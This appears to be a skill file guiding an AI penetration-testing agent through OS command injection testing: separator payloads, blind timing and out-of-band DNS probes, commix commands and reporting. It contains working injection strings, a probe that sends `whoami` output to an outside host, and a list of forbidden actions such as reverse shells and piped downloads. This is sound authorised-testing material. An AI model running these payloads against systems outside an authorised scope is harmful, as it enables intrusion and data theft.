---
name: command-injection-testing
description: Use when input may reach a shell command (ping/nslookup fields, filenames for converters, diagnostics pages) or shell errors appear. Separators, blind time and DNS detection, commix, harmless proof.
---

# OS command injection

## Ground rules

- Scope, rate limits, the proxy flag of each tool and safe defaults come from the **pentest-tools** skill. Load it before the first tool run.
- `curl` and Python `requests` already go through the recording proxy and trust its CA, so their exchanges can be cited later with `traffic_search`. commix needs its `--proxy` flag.
- A scanner hit is a lead. Reproduce it by hand, then save it with `report_finding` and cite the confirming request and response.
- **Proof commands only:** `id`, `whoami`, `hostname`, `uname -a`, `sleep N`, a DNS lookup of your interactsh host. Nothing that writes, deletes, downloads, opens a shell or persists: no reverse shells, no `curl … | sh`, no cron entries, no new users. ARTEX's intercept rules block several destructive patterns; don't work around them.
- One proof is enough. Don't browse the server's filesystem after confirming.

## Detect

Inject after a valid value so the original command still succeeds:

| Separator | Unix | Windows |
|---|---|---|
| Sequence | `;id` | `&whoami` |
| And / or | `&&id`, `\|\|id` | `&&whoami`, `\|\|whoami` |
| Pipe | `\|id` | `\|whoami` |
| Substitution | `$(id)`, `` `id` `` | — |
| Newline | `%0aid` | `%0awhoami` |

- Inside quotes, close them first: `';id;'`, `";id;"`.
- **Blind, by time:** `;sleep 5` (Windows: `& ping -n 6 127.0.0.1`). Compare 0, 5 and 10 seconds and repeat before believing it.
- **Blind, out-of-band:** start `interactsh-client` (pentest-tools → Out-of-band), then `;nslookup <oast-host>` or `$(nslookup $(whoami).<oast-host>)` — the subdomain brings the user name back.
- **Argument injection** when separators are filtered: input that starts with `-` reaches the tool as an option (`-o`, `--output`, `-exec`, `--use-compress-program`).

## commix

```bash
commix --url="<url>" -p <param> --batch --level=1 ${HTTP_PROXY:+--proxy="$HTTP_PROXY"}
```

From a recorded request: `commix -r req.txt -p <param> --batch`. Stop once commix confirms the technique. `--os-cmd` only with `id` or `hostname`; never commix's shell, upload or file-write options.

## Report

- Severity: critical whenever commands run on the server, even as an unprivileged user. State the user from `id`.
- Include the parameter, the payload, the response or the timing/out-of-band evidence, and the output of `id` / `hostname`.
- Fix: don't build shell commands from input; call library functions, or exec with an argument array and no shell; strict allow-lists for hosts and filenames; run the service unprivileged.
